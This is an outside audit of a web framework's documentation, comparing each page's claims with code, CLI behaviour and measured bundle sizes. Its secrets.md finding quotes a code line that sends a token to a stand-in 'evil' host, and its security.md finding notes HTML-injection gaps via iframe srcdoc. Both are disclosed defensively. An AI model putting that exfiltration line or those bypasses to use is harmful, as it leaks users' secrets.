# 14-D.4: docs audit (outside review)

Scope: all 33 pages in `docs/*.md` (7,435 lines), checked against what users actually get. That means `packages/*/src`, the `exports` and `bin` fields of `packages/*/package.json`, `packages/compiler/SPEC.md`, `examples/`, and the CLI. For the CLI the sources were the `COMMANDS` table in `packages/toolchain/src/cli.js:190-214` and `qat --help`. Docs and code were not modified. Scratch scripts and repros are in `reports/14-d/docs-audit/`:

- `check-docs.mjs`: the mechanical checker (output in `check-docs.out`).
- `exports.mjs`: lists the export map.
- `scratch-A/` … `scratch-D/`: per-page repros, compiled snippets, size runs.
- `sections/`: the per-page tables, which are concatenated below.

## Method

**1. Mechanical pass** (`node reports/14-d/docs-audit/check-docs.mjs [--json]`):

- **Links.** It extracts every Markdown link outside code: 141 in total, of which 133 are relative and 8 external (the external ones were not fetched). It resolves each relative target and every `#anchor`, using GitHub slugs with duplicate suffixes, plus `<a id|name>`.
  **Result:** 0 broken links, 0 broken anchors.
- **CLI flags.** It extracts every `qat <cmd> … --flag` in inline code and fenced code and checks each one against the CLI's own `COMMANDS` table, which it parses out of cli.js.
  **Result:** all 152 mentions are accepted.
  - The 7 "unknown command" hits are prose, not commands: `npm create qat my-app`, `import qat from …`, error-message text.
  - A second sweep looked for bare `--flag` tokens anywhere that no qat command accepts. It found only flags of other tools, and each one checks out:
    - `eslint --fix`.
    - `qat-sync-server --room/--store`, which `packages/sync-server/bin/qat-sync-server.js:4-15` accepts.
    - `benchmarks/devtools/run.mjs --runs/--label`, which the script accepts.
    - `benchmarks/scale/generate.js --ssr`, which the script accepts.
    - `compress --stream`, which compress.md:262 itself states "is not built".
- **Imports.** It extracts every `import … from '<qat package>'` in fenced code. It checks the subpath against the package's `exports`, then loads the real module (under happy-dom globals) and checks every named import. If the module does not export the name, it falls back to the `.d.ts`. `qat/test` is mapped to `@qat/test`, because that is how `@qat/test/vitest` resolves it.
  **Result:** 0 missing subpaths and 0 missing runtime exports. The 10 "type-only" hits are compile-time macro imports, which the compiler was confirmed to strip:
  - `state`, `derived`, `mount`, `If`, `For`, `emits`, `expose` in tsx.md:62 and :103.
  - `state` and `withModifiers` in events.md:156.

**2. Semantic pass, per page.** Every page was read in full, and its claims were traced to source.

- **Snippets:** `.qx` and `.tsx` snippets were compiled with `compile()` from `packages/compiler/dist/index.js`, and their diagnostics and output were inspected.
- **Plain JS examples:** run with node or Vitest under happy-dom, against `packages/*/dist`.
- **Sizes:** checked with `size-limit --json` (saved in `scratch-A/size.json` and `scratch-D/size-limit.json`) and by gzipping dist files.
- **Timings:** checked against `ci.budgets.json` and local runs.
- **CLI behaviour:** checked by running the commands on scratch copies of the examples: `init`, `check --json`, `migrate --audit/--dry/--map/--config`, `federate`, `compress --analyze`, `add`, `env`, `upgrade --dry` and `test`.

## Totals

| verdict | rows |
|---|---|
| OK (listed) | 301 |
| STALE | 37 |
| WRONG | 17 |
| MISSING-LIMIT | 33 |
| BROKEN-EXAMPLE | 4 |
| UNVERIFIABLE | 22 |
| BROKEN-LINK | 0 |
| **non-OK total** | **113** |

## Summary: non-OK findings per page

| page | non-OK | breakdown |
|---|---|---|
| why.md | 9 | STALE 5, MISSING-LIMIT 2, WRONG 1, UNVERIFIABLE 1 |
| compress.md | 8 | STALE 5, MISSING-LIMIT 2, WRONG 1 |
| load.md | 7 | MISSING-LIMIT 3, STALE 2, WRONG 1, BROKEN-EXAMPLE 1 |
| debug.md | 7 | STALE 4, WRONG 1, UNVERIFIABLE 2 |
| router.md | 7 | MISSING-LIMIT 3, STALE 2, WRONG 2 |
| state.md | 6 | MISSING-LIMIT 3, STALE 1, WRONG 1, UNVERIFIABLE 1 |
| README.md | 6 | STALE 4, WRONG 1, MISSING-LIMIT 1 |
| runtime.md | 5 | STALE 4, MISSING-LIMIT 1 |
| optimization.md | 4 | WRONG 3, MISSING-LIMIT 1 |
| form.md | 4 | MISSING-LIMIT 4 |
| styling.md | 4 | MISSING-LIMIT 2, WRONG 1, BROKEN-EXAMPLE 1 |
| testing.md | 4 | MISSING-LIMIT 2, WRONG 1, STALE 1 |
| components.md | 4 | STALE 1, MISSING-LIMIT 1, UNVERIFIABLE 2 |
| collaboration.md | 3 | STALE 1, MISSING-LIMIT 1, UNVERIFIABLE 1 |
| datagrid.md | 3 | BROKEN-EXAMPLE 1, MISSING-LIMIT 1, UNVERIFIABLE 1 |
| federation.md | 3 | STALE 2, UNVERIFIABLE 1 |
| migrate.md | 3 | STALE 2, UNVERIFIABLE 1 |
| scale.md | 3 | STALE 1, WRONG 1, UNVERIFIABLE 1 |
| server.md | 3 | MISSING-LIMIT 1, UNVERIFIABLE 2 |
| browsers.md | 2 | STALE 1, UNVERIFIABLE 1 |
| dev.md | 2 | STALE 1, UNVERIFIABLE 1 |
| head.md | 2 | MISSING-LIMIT 1, UNVERIFIABLE 1 |
| reactivity.md | 2 | UNVERIFIABLE 2 |
| secrets.md | 2 | WRONG 2 |
| security.md | 2 | MISSING-LIMIT 2 |
| virtual.md | 2 | WRONG 1, UNVERIFIABLE 1 |
| backend.md | 1 | MISSING-LIMIT 1 |
| graph.md | 1 | UNVERIFIABLE 1 |
| threat-model.md | 1 | UNVERIFIABLE 1 |
| tsx.md | 1 | MISSING-LIMIT 1 |
| vault.md | 1 | BROKEN-EXAMPLE 1 |
| vitals.md | 1 | UNVERIFIABLE 1 |
| events.md | 0 | (all examples compile; macro imports stripped) |

(Counts include UNVERIFIABLE rows. Some section files give a `Non-OK:` line that excludes them; the table above counts every non-OK row in each section.)

## Top 10 docs problems

1. **testing.md:13-14 (WRONG).** The page says "Every test on this page is a file of `examples/shop`, and runs there". None of the five tests exists. The only `*.test.ts` under `examples/` is `examples/workerd/test/live.test.ts`.
   Related, testing.md:7-11 (MISSING-LIMIT, and a product bug): `qat test` uses Vitest's default include pattern, so it also picks up Playwright `e2e/*.spec.js`. **Repro:** `qat test examples/shop` fails all 11 test files and exits 1.
2. **secrets.md:55 and :75 (WRONG).** The page says the secret-flow check "does not miss one". In plain JS, `img.src = '/i?' + token` and `script.src = 'https://evil/?' + token` get no diagnostic at all, and `a.href = … + token` only gets the `QX-SECRET-ESCAPES-UNCHECKED` warning. Repro: `scratch-D/sec/`.
3. **secrets.md:81 (WRONG).** A secret array's `map`, `forEach` and `filter` are broken: `s.map(f)` returns `[ <3 empty items> ]`, `forEach` calls its callback 0 times, and `filter` returns `[]`. The Proxy in `packages/qat/src/secret.ts:29` has no `has` trap. Repro: `scratch-D/secret-array.mjs`.
4. **state.md:60 (WRONG).** The page says a `store()` "is deep for … Maps and Sets". `store()` never loads `qat/deep/collections`, so a Map field's `.set()` notifies nothing (the effect ran once), and `persist` saves the Map as `{}`. Repro: `scratch-D/store.mjs`.
5. **load.md:195 (BROKEN-EXAMPLE) and load.md:162 (WRONG).**
   - The retry example, `retry(() => api.orders.replace(…), { write: true })()`, runs once rather than retrying: the arrow carries no `.idempotent` flag. It makes 4 calls only when the operation itself is passed. Repro: `scratch-C/retry.mjs`.
   - "A new key starts the list again" is false for `@qat/load/pages`. A `next()` still in flight lands in the new list (result `['b-0','a-1']`), and pages after the first are fetched without an abort `signal` (`packages/load/src/pages.ts:41`). Repro: `scratch-C/pages-race.mjs`.
6. **styling.md:30 (BROKEN-EXAMPLE).** The example `style={{ color, marginTop: 4 }}` compiles to `_div.style.setProperty('margin-top', '4')`. That value is unitless, so browsers drop it silently. There is no px coercion and no diagnostic.
7. **README.md:19 (WRONG, front page).** The React → Qat dictionary row reads `load` + `{if x.loading}`, which does not compile:
   `QX-BLOCK-SYNTAX Malformed {if}: ( was expected` / `QX-BLOCK-STRAY` / `QX-PARSE`.
   The grammar requires `{if (x.loading)}`. The same page is also stale:
   - The status table stops at Phase 6a / `0.9.0-next.0`, but the packages are at `0.9.0-rc.2`.
   - The entry-point list misses about 10 `qat/*` subpaths and most `@qat/*` packages.
   - 19 of the other 32 pages are not linked from it.
8. **router.md:121-123 (WRONG and MISSING-LIMIT).**
   - The page says the router has no live region. It does: it appends `<p aria-live=polite>` with `document.title` (`packages/router/src/index.ts:299`, `:368`).
   - It quotes a "2.7 kB budget". The size-limit is 2.9 kB, and the router measures 2,876 B.
   - The "unsaved changes" `onNavigate` guard is skipped on back/forward (`index.ts:234`), and the page does not say so.
9. **security.md:18-27 (MISSING-LIMIT).** The page says `innerHTML` is the only way to insert HTML.
   - `<iframe srcdoc={data}>` compiles to a plain `attr()`, with no `QX-HTML` warning, and its scripts run.
   - `<object data={u}>` skips the `javascript:` URL check.
   Related, head.md:13 and :22-24 (MISSING-LIMIT): `<link>` tags are deduplicated by rel+href, so a page's canonical link does not replace the one from `index.html`. The page's own Product example leaves two `<link rel="canonical">` tags.
10. **Measured numbers across the marketing and how-to pages are out of date** (why.md, compress.md, runtime.md, dev.md, collaboration.md, load.md):

    | page:line | figure | docs say | measured |
    |---|---|---|---|
    | why.md:10-17 | load | 1.18 kB | 1.37 kB |
    | why.md:10-17 | all first-party packages | 14.50 kB | 14.90 kB |
    | why.md:10-17 | bridges | 732 B | 777 B |
    | why.md:10-17 | initial JS, new app | 4.99 kB | 5.25 kB |
    | why.md:10-17 | initial JS, shop | 10.42 kB | 11.41 kB |
    | compress.md:28, :395 | shop chunks | 20 | 25 |
    | compress.md:28, :395 | shop initial JS | 9 kB | 11.41 kB |
    | compress.md:28, :395 | shop core | 3.6 kB | 3.75 kB |
    | runtime.md:10 | whole package | ≤ 6.1 kB | 6,486 B (budget 6.5 kB) |
    | runtime.md:602, collaboration.md:75 | `qat/sync` | 2.2 kB | 2,631 B |
    | load.md:233 | first-party budget | 11 kB | 15 kB is enforced |
    | dev.md:106 | `qat dev` cold start on shop | ~15 ms | 43.7 ms locally; CI medians 46-61 ms Linux, 59-116 ms Windows |

    The Windows medians are over the "<100 ms" target the docs cite. Two more items on why.md:
    - why.md:48 tells readers to run `benchmarks/official/run.sh`, which does not exist (only `run.mjs`).
    - why.md:44 says every benchmark row is within budget, but `phase-8.txt` shows rows 07/08 over the 1.05 limit.

**Next in severity:**

| page:line | verdict | problem |
|---|---|---|
| compress.md:20-21, :427-429 | WRONG | Say the entry route's CSS is inlined, but in a routed app it is not: the shop's `index.html` has no `<style>`. |
| compress.md:719 | WRONG | Says `@qat/policy`'s `can()` drives audience builds; no code does. |
| compress.md:734, :791 | STALE | Describe `qat/i18n` as future work, but it ships, and the `plural()` API they name does not exist. |
| optimization.md:51-60 | WRONG | Say a `qat dev --count` profile counts signal writes. `client/count.js` never sends them, so `--suggest`'s "signals never written" hint cannot fire. |
| optimization.md:46 | WRONG | Says `qat.profile.json` is "git-ignored"; no `.gitignore` template lists it. |
| vault.md:53 | BROKEN-EXAMPLE | `qat add VaultUnlock` fails with "no component VaultUnlock"; the working command is `qat add vault`. |
| datagrid.md:54 | BROKEN-EXAMPLE | In `.qx`, `visibility({ hidden: prefs.hidden })` compiles to the array value, so `hidden()` throws. |
| virtual.md:53 | WRONG | Names an `initial` option that `virtual()` does not have. |
| federation.md:262-268 | STALE | Say Angular remotes "include its JIT compiler … until its AOT build". `federation-bridged.js:279/327` already builds them AOT, and the page does not say that needs `@angular/compiler-cli`. |
| debug.md:258-259 | WRONG | Say every JSON output carries `$schema` + `version: 1`, but `check --explore/--impact --json` print `{ schema: 1 }`. |
| debug.md:217-230 | STALE | Describe the `selector()` hot spot and the `__qat_dev_reg` leak as unfixed; both are fixed (`devtools index.ts:665/690`, `hmr.js:64-87`). |
| browsers.md:17 | STALE | Marks Declarative Shadow DOM as "Phase 7", but `@qat/server/element` and `@qat/resume/element` already ship it. |
| migrate.md:31-73, federation.md:126/267/407 | STALE | Internal labels ("Phase 6", "D100", "B7", "the owner's three required gaps") leak into user docs. |

**Not docs errors, but surfaced by the audit:**
- `--count`, `--profile`, `--suggest`, `--https` and `--force` are accepted by the CLI (`cli.js:191-197`) but missing from `qat --help`.
- The `QX-BRIDGE-ISLAND` message still says Vue costs about 20 kB (`bridge.ts:19`); the docs and build say 32.15 kB.
- Several doc examples trip the compiler's own a11y lint (warnings only): backend's Signup, Join and Header, and collaboration's todo checkbox.

---

# Per-page findings

## docs/README.md

Non-OK: 6

| claim | where in code | verdict | note |
|---|---|---|---|
| Counter example (README.md:33-46) compiles and runs once; clicking updates one text node | `compile()` of the snippet: `signal(deep(props.start…))`, `on(_button$1,'click',…)`, `insert(…, count)`; no diagnostics | OK | scratch-A/counter.qx |
| `onClick` "is accepted on elements too" (README.md:23) | compiles to `on(el,'click',…)` with no diagnostic | OK | |
| Links (CHANGELOG, SPEC.md, DESIGN.md, ROADMAP, CONTRIBUTING, SECURITY, anchors `compress.md#on-first-render`, `reactivity.md#large-collections`) resolve | check-docs.mjs | OK | |
| `lazy` reserved, components in a closed `{if}` load on first render (README.md:28) | compiler `RESERVED` includes `lazy`; compress "split" first-render chunks | OK | |
| Reserved word list (README.md:27-28) is the full set | `packages/compiler/dist` `RESERVED` = `… defer transition invariant static` | STALE | `invariant` is reserved by the compiler but missing from the doc's list |
| Dictionary: `Suspense` + `use()` → `load` + `{if x.loading}` (README.md:19) | block parser requires parentheses | WRONG | `{if r.loading}…{/if}` → `QX-BLOCK-SYNTAX: Malformed {if}: ( was expected`, `QX-BLOCK-STRAY`, `QX-PARSE` (repro: scratch-A/counter.qx before fix). Must be `{if (r.loading)}` — the first page teaches syntax that does not compile |
| Status table ends at "Phase 6a ✓" and "First prerelease, `0.9.0-next.0` (packed, not published)" (README.md:55-65) | `packages/qat/package.json` version `0.9.0-rc.2`; CHANGELOG has `0.9.0-rc.1` and `Unreleased` above `0.9.0-next.0`; browsers.md/compress.md refer to Phases 7–11 features that ship (server rendering, sync, vault, policy) | STALE | status table is several phases and two prereleases behind |
| `qat/*` entry points list (README.md:72-78) | `packages/qat/package.json` exports also: `./i18n`, `./version`, `./version/live`, `./sync`, `./live`, `./live/ws`, `./secret`, `./scenario`, `./invariant`, `./collections` | STALE | 10 shipped entry points are not listed (runtime.md documents several of them) |
| `@qat/*` packages list (README.md:79-82) | packages also export `@qat/server`, `@qat/resume`, `@qat/vault`, `@qat/policy`, `@qat/vitals`, `@qat/graph`, `@qat/schemas`, `@qat/test`, `@qat/devtools`, `@qat/sync-server`, `@qat/sync-yjs`, `@qat/tanstack-query`, `@qat/bridge-vue`, `@qat/bridge-angular`, `@qat/report-*`, `@qat/stack`, `@qat/eslint-plugin`, `@qat/prettier-plugin`… | STALE | the "packages you import yourself" list omits most packages; Angular/Vue bridges missing although the Status table names the Angular bridge |
| "More" index (README.md:84-100) | docs/ has 33 pages; README links 13 of the other 32 | MISSING-LIMIT | 19 pages are reachable from nowhere on the front page: state, router, form, server, testing, collaboration, vault, secrets, security, threat-model, tsx, styling, components, graph, vitals, scale, head, browsers, backend |
## docs/backend.md

Non-OK: 1 (MISSING-LIMIT 1)

Run: `reports/14-d/docs-audit/scratch-C/backend-check.mjs backend --sh` — the page's jsx/ts blocks written into a copy of examples/shop (as `packages/toolchain/test/docs-backend.test.ts` does), `qat check --json`, and the page's commands run there.

| claim | where in code | verdict | note |
|---|---|---|---|
| backend.md:14-15 every example type-checks inside examples/shop (`packages/toolchain/test/docs-backend.test.ts`) | packages/toolchain/test/docs-backend.test.ts | OK | Reproduced: 0 errors on the 9 written examples. (12 warnings: the Signup/Join/Header examples' inputs and `<select>` have no labels — `QX-A11Y-LABEL` — and bare text `QX-I18N-BARE-TEXT`; the page's own examples fail the a11y lint components.md describes.) |
| backend.md:19-25, 86-88, 190-192, 230-232 `qat api openapi.json --out src/contract`, `--api-drift`, `--policy`, `i18n extract` | toolchain/src/cli.js:191-193 | OK | All exit 0 in the copy (`qat api: 2 operations`; `--policy` "4 declared, 1 unused, 8 of 10 routes reachable without any permission"; extract "54 keys used, every locale has them"). |
| backend.md:27-29 `package.json#qat.api = { source, out, validate }` | toolchain/src/api.js:594-600 | OK | `validate: true` is written only when `--validate` was used. |
| backend.md:37-39 the compiler keys an operation load `['reviews.list', { id }]` | compiler macros.ts:571 (`operationKey`) | OK | Compiled: `createLoad(…, { key: () => ["reviews.list", { id: props.id }] })`. |
| backend.md:65-79 `ApiError` with typed `status`/`body` | api.js:497 (generated runtime) | OK | Type-checks. |
| backend.md:90-92 `QX-API-CONTRACT` warning in dev; none in a build | api.js:497, 524-532 | OK | Guarded by `import.meta.env?.DEV`, in `validate.ts`. |
| backend.md:96-99 `QX-FORM-UNKNOWN-FIELD` "is a compile error" | toolchain/src/api.js:630-635 | MISSING-LIMIT | It is produced by `qat check` (toolchain, from the program graph), not by the compiler: `compile()` / the dev overlay do not report it. Wording only. |
| backend.md:143, 159-160 `QX-POLICY-UNKNOWN` with nearest-name fix; `policy.d.ts` | compiler diagnostics.ts:143 | OK | docs-backend.test.ts:70-75 checks it fires on `orders.plcae`. |
| backend.md:197 `qat/i18n` runtime 600 B | size-limit | OK | 600 B / 600 B. |
| backend.md:223-228 `QX-I18N-MISSING-KEY`, `QX-I18N-BARE-TEXT` (`i18n-ignore`), `QX-I18N-DEFAULT-DRIFT`, `--defaults` | diagnostics.ts:139-142; cli.js:193 | OK | |
| backend.md:249-252 `sentry({ dsn, release })`, `otel({ endpoint, service })`, `otel({ tracer })`, `type Tracer` | report-sentry/src/index.ts:15-24, 115; report-otel/src/index.ts:18-37, 85 | OK | |
| backend.md:254 `@qat/report-sentry` 1.15 kB | size-limit | OK | 1154 B. |
| backend.md:266-268 `@qat/stack` `resolve(error)` → `{ type, message, frames: [{ fn, file, line, col, mapped, app }], cause? }` | stack/src/index.ts:14-31, 130 | OK | Exact. |
## docs/browsers.md

Non-OK: 2

| claim | where in code | verdict | note |
|---|---|---|---|
| Scoped CSS by attribute selector everywhere; `@scope` only with `<style scope="native">` (browsers.md:13-14) | `packages/compiler/src/css.ts:4`, `src/index.ts:145` (`st.attrs.scope === 'native'`) | OK | |
| View Transitions used for route changes when available (browsers.md:15) | `packages/router/src/index.ts:303` (`document.startViewTransition` feature-detected) | OK | |
| `idle()`/`defer()` use `scheduler.postTask` / `requestIdleCallback`, else `setTimeout` (browsers.md:16) | `packages/qat/src/schedule.ts:15` | OK | |
| CSS prefixed/lowered for `browserslist` with Lightning CSS; JS not transpiled (browsers.md:21-22) | `packages/toolchain/src/css.js:97-109` | OK | |
| Declarative Shadow DOM: "server rendering of `define(…, { shadow: true })` (Phase 7)", without it "`attachShadow` on the client, as today" (browsers.md:17) | `@qat/server/element` (`packages/server/src/element.ts`) and `@qat/resume/element` are exported and size-gated ("Declarative Shadow DOM") | STALE | written as future work; the feature ships |
| "Tested in Chrome, by every Playwright suite" (browsers.md:23) | not checked (no browser run in this audit) | UNVERIFIABLE | |
## docs/collaboration.md

Non-OK: 2 (STALE 1, MISSING-LIMIT 1; UNVERIFIABLE 1)

Run: `reports/14-d/docs-audit/scratch-C/sync-e2e.mjs` (the page's relay — `relay({ store: file(dir), cap })` + `attach(server, rooms, { onJoin })` — and two `shared()` clients over Node's WebSocket), the `qat-sync-server --room` inspector, `live-hub.mjs` (the page's `server/live.js` on node:sqlite + `withLive`), `scenario-example.mjs` (the Orders scenario page extracted from the doc and mounted).

| claim | where in code | verdict | note |
|---|---|---|---|
| collaboration.md:9-16, 114-122 `shared(initial, { room })`, `room(doc)` with `status()`, `pending()`, `present()`, `others()`, `me` | packages/qat/src/sync.ts:36-63, 164, 355 | OK | Two clients: status `open open`; concurrent pushes merge to the same `[from b, from a]` on both (newest first, as line 68 says); a write on one shows on the other; `pending` 0. |
| collaboration.md:79-85 options `room`, `version` (1), `migrate`, `persist: 'local'`, `url` | sync.ts:36-49 | OK | (Also `persist` takes a Storage-shaped adapter and there is a `socket` option; not documented, minor.) |
| collaboration.md:74-75 "`qat/sync` is 2.2 kB gzip with its CRDT (665 B of that)" | size-limit | STALE | Measured 2631 B and 868 B (limits 3 kB / 1 kB). |
| collaboration.md:118, 150-151 `onJoin` false → `'denied'` | sync-server/src/index.ts:270 | OK | Ran: room refused by `onJoin` → `denied`. |
| collaboration.md:152-153 "`cap` … A write past it is refused" | sync-server/src/index.ts:149; sync.ts:53 | MISSING-LIMIT | Past the cap the relay closes the socket (4013, "the room is full") and the client's status becomes `'denied'` for the whole room; the queued writes stay pending. Ran with `cap: 2000`: status `denied`, `pending 16`. The page says only that the write is refused. |
| collaboration.md:154-155 stores `memory()`, `file(dir)`, `postgres(client)` | sync-server/src/index.ts:64-90 | OK | |
| collaboration.md:157-158 `qat-sync-server --room board --store file:./rooms` prints version, size, clients, never content | packages/sync-server/bin/qat-sync-server.js:4-15 | OK | Ran: `{ room, version: 1, ops: 3, bytes: 147, clients: 0, present: 0 }`. |
| collaboration.md:128-131, 159-160 `Cache-Control: private, no-store`; `withSync(handler, rooms)` | sync-server/src/index.ts:284-303 | OK | |
| collaboration.md:135-136 `qat dev`/`qat preview` relay at `/__qat/sync`, rooms in `node_modules/.qat/sync` | toolchain/src/dev.js:364-367; preview.js:17-20 | OK | |
| collaboration.md:54-60 `yjs('notes-7')`, `.text('body')`, `body.y`, `body.value()` | sync-yjs/src/index.ts:14-30 | OK | |
| collaboration.md:74 "Yjs is 29 kB gzip; Loro and Automerge ship over 1 MB of WASM" | — | UNVERIFIABLE | Third-party sizes. |
| collaboration.md:167-185 `load(fn, { live: true, key })`; `QX-LIVE-KEY` without a key, unless an api operation keys it | compiler macros.ts:554-559; diagnostics.ts:172 | OK | The product.qx example compiles to `live(createLoad, …)` with no diagnostic; without a key → `QX-LIVE-KEY`. |
| collaboration.md:191-201 `live({ resolve })`, `sqlite(hub, db)`, one read `GET /__qat/live?k=` | server/src/live.ts:47, 217, 234 | OK | Ran: `GET /__qat/live?k=["stock","5"]` → `200 3`; unknown id → `0`. |
| collaboration.md:206-222 defaults: coalescing 50 ms, cap 50 keys, poll 1000 ms, sqlite 200 ms, Postgres channel `qat_live` | live.ts:48-49, 178, 193, 217 | OK | |
| collaboration.md:212-214 `import 'qat/live/ws'`; `attach(server, relay, { live: hub })` | qat package.json `./live/ws`; sync-server/src/index.ts:250-256 | OK | |
| collaboration.md:242-274 the scenario Orders page (`scenario`, `s.mutate`, `trial.of`, `<Compare scope>`, `scoped`, `commit()`) | packages/qat/src/scenario.ts:42-68, 202, 227 | OK | Ran: Try → `main: 0 on the way` / `scenario: 1 on the way`, no request; Commit → one `setStatus('10479','On the way')`, main shows 1. |
| collaboration.md:281 `<App scope={s} />` renders any component under a scenario | compiler/src/jsx.ts:1341, 1384 | OK | Compiled to `within(scope, …)`. |
| collaboration.md:297-301 `QX-SCENARIO-UNTRACKED` (warning; error with `--strict`), `QX-SCENARIO-STATIC`, `QX-SYNC-STATIC` | diagnostics.ts:170-175; cli.js `--strict` help | OK | |
| collaboration.md:229, 234-235, 303, 309 `examples/workerd/test/live.test.ts`, shop's live stock, admin's live status and "Try: move to courier", `examples/sync` two-context tests | examples/* | OK | All exist (shop detail.qx:20, admin orders.qx:39, sync/e2e/sync.spec.js). |
| collaboration.md:19-45 `src/app.qx` todo example | — | OK | Compiles; one `QX-A11Y-LABEL` warning on the checkbox (unlabelled). |
## docs/components.md

Non-OK: 2 (STALE 1, MISSING-LIMIT 1; UNVERIFIABLE 2)

Run: `reports/14-d/docs-audit/scratch-C/components-examples.mjs` (card/usage, tabs/product compiled and mounted; a11y diagnostics), `ui-a11y.mjs`, `qat check` with `package.json#qat.lint` (`scratch-C/lintcfg`), `qat compress examples/bridge-vue` and `examples/bridge-angular`.

| claim | where in code | verdict | note |
|---|---|---|---|
| components.md:5-35 `children` + `slots.name` by `slot="…"` | compiler (jsx) | OK | Ran: `<header><h2>Title</h2></header>…<p>Body</p>…<footer><small>Footer</small></footer>`. |
| components.md:47-101 compound Tabs with `emits`, `shallow`, `provide`/`inject`, `Tabs.Tab = Tab`, `bind:value` controlled | examples/shop/src/components/tabs.qx exists | OK | Ran: initial `A:shown R:hidden`; click second tab → `A:hidden R:shown`, parent `tab = 'reviews'`. |
| components.md:132-137 bridge entries `@qat/bridge-vue/island`, `@qat/bridge-angular/island` | packages/bridge-*/package.json exports; compiler/src/bridge.ts:18-22 | OK | Both subpaths exported; compiler wraps with them. |
| components.md:148-152 `bridged: Vue 32.15 kB gzip for src/app.qx#VueDatePicker`; `QX-BRIDGE-ONLY`, `QX-BRIDGE-ISLAND` (info) | toolchain/src/compress.js:832; compiler/src/diagnostics.ts:84-85 | OK | `qat compress examples/bridge-vue` prints `bridged: Vue 32.15 kB gzip for src/app.qx#DatePicker (routes /)`. |
| components.md:166-167 Vue ≈ 32 kB, Angular ≈ 98 kB AOT | compress output | OK | Measured 32.15 kB and 97.98 kB. |
| (same) cost shown to the user | packages/compiler/src/bridge.ts:19 | STALE | The docs are right, but the `QX-BRIDGE-ISLAND` diagnostic the user sees still says Vue costs `≈ 20 kB` (bridge.ts:19); the doc and the build print 32 kB. React is `≈ 45 kB` there, not documented on this page. |
| components.md:161 "Streaming is not supported inside a bridged subtree" | bridge-vue/src/server.ts:8, 19 | OK | Vue SSR is a `stream: 'critical'` load. |
| components.md:144 Angular runs zoneless, one application | bridge-angular/src/mount.ts:6, 14 | OK | |
| components.md:181-187 a11y table: ALT (error), NAME, CLICK, LABEL, TABINDEX (warnings) with the listed fix-its | compiler/src/a11y.ts | OK | Ran all five triggers: severities and fix texts match (`alt=""`, `aria-label=""`, `role="button" tabindex="0"`, `tabindex="0"`). |
| components.md:189-205 Search example is clean | — | OK | 0 diagnostics. |
| components.md:207-223 `qat-ignore` in JSX braces, in script (`a11y-alt` lint name), several codes per comment | compiler/src/context.ts:295 | OK | All three suppress. |
| components.md:227-229 `package.json#qat.lint` (`off`/`warn`/`error`) | toolchain/src/cli.js:31 | OK | `a11y-name: off` removed QX-A11Y-NAME, `a11y-tabindex: error` raised TABINDEX to error in `qat check --json`. |
| components.md:179 fix-it via `eslint --fix` | @qat/eslint-plugin | UNVERIFIABLE | Not run (no ESLint config in scratch). |
| components.md:231 qat/ui compiles with none of these diagnostics | packages/ui/components | OK | 91 .qx/.tsx files, 0 QX-A11Y diagnostics. |
| components.md:232 zero axe violations in every state of examples/ui-gallery | examples/ui-gallery/e2e/axe.spec.js | UNVERIFIABLE | Playwright suite exists; not run. |
| components.md:169-170 `@angular/compiler` not in the bundle (275 kB with it) | dist of bridge-angular | MISSING-LIMIT | True for the browser chunks; the server build (`dist/server/app-*.mjs`) does contain template-compiler code (`parseTemplate`/`makeBindingParser` match). Minor: say "browser bundle". |
## docs/compress.md

Non-OK: 8

Checked by building `examples/shop` (`qat compress examples/shop --out scratch-A/shop-dist --analyze`, output in scratch-A/shop-analyze.txt), `examples/bundle-cases` with `--audience officer --audience admin`, and a fresh `qat init` app; dist JSON validated with `@qat/schemas` `validate()`.

| claim | where in code | verdict | note |
|---|---|---|---|
| Every build writes `report.json` (`$schema …/report/v1.json`) and `proof.json` (`…/proof/v1.json`: commit, toolchain + compiler versions, lockfile SHA-256, files) (compress.md:29-30,213-216,238-240) | shop build: report keys `$schema version toolchain totals chunks routes modules decisions`; proof `toolchain: {version, compiler}`, `lockfile: {file, sha256}` | OK | |
| `dist/csp.json`, `audit.json`, `core.json`, `manifest.json`, `env.json`, `versions.json`, `i18n.json` carry `$schema` + version and validate (compress.md:633-657) | `validate()` returned `[]` for all nine files of the shop build | OK | |
| `--analyze` prints chunk sizes, route sets, per-chunk placement rules, core units kept/removed with file:line (compress.md:32-55,396-413) | shop-analyze.txt has each section in that shape | OK | |
| Content addressing via import map, stable names (compress.md:175-191) | shop `index.html` `<script type="importmap">` | OK | |
| `--audience`: absent not hidden; `dist/<name>/` each with `audience.json`, `csp.json`, `audit.json` (compress.md:693-717) | bundle-cases build: `bc-dist/officer/` + `admin/`; `grep -rli admin bc-dist/officer` → nothing; `audience.json` present | OK | |
| `static()` stopped after 5 s (compress.md:121) | `packages/toolchain/src/static-eval.js:60` `STATIC_MS = 5000` | OK | |
| `qat budget` window formats `28d 12h 2w ms`, exit 2 without a build, flags (compress.md:500-537) | `packages/toolchain/src/budget.js:110-117,261`; `cli.js` COMMANDS.budget | OK | |
| `@qat/graph/budget` `budgetTable`, `budgetText` (compress.md:540-545) | `packages/graph/src/budget.js:87,205`; export `./budget` | OK | |
| `--pwa` under `--base`: worker at `<base>sw.js`, manifest `start_url`/`scope` = base (compress.md:300-301) | `packages/toolchain/src/pwa.js:45,85-86` | OK | |
| `readManifest`, `validate` from `@qat/schemas` (compress.md:659-664) | `packages/schemas/src/index.js:217,239` | OK | |
| Shop: "20 chunks, 9 kB gzip of JavaScript in the entry's set, 10.3–14.3 kB per route; a second build … 0.07 s" (compress.md:28-29) | today: "25 chunks, initial JS 11.41 kB gzip"; route sets 13.36–17.89 kB; rebuild 0.15 s | STALE | every number has moved (chunks +5, routes +3.5 kB) |
| "A static landing page ships 1.6 kB of core; the shop 3.6 kB" (compress.md:395) and sample "core 3.65 kB" (399) | shop build: "core 3.75 kB of 4.06 kB"; fresh `qat init` app: 2.29 kB | STALE | minor drift |
| CSS: "the entry route's CSS is inlined into index.html" (compress.md:20-21), and csp.json hashes the inline style "(the entry route's CSS)" (427-429) | `compress.js:336-341`: only CSS of the entry chunk's *static* set is inlined; `page()` targets are split chunks | MISSING-LIMIT | in a routed app nothing is inlined: shop `index.html` has no `<style>`; route `/`'s `home-*.css` and `tabs-*.css` are separate files injected by JS (`manifest.json`), so first paint of `/` waits on JS; `csp.json` has no style hash. The doc should say "CSS imported statically by the entry", not "the entry route" |
| `package.json#qat` table: `adapter` is `"node"`, `"edge"` or `"static"` (compress.md:623) | `cli.js:111,124`, `preview.js:36`: also `"edge-cloudflare"` | STALE | a valid adapter value is missing from the settings table |
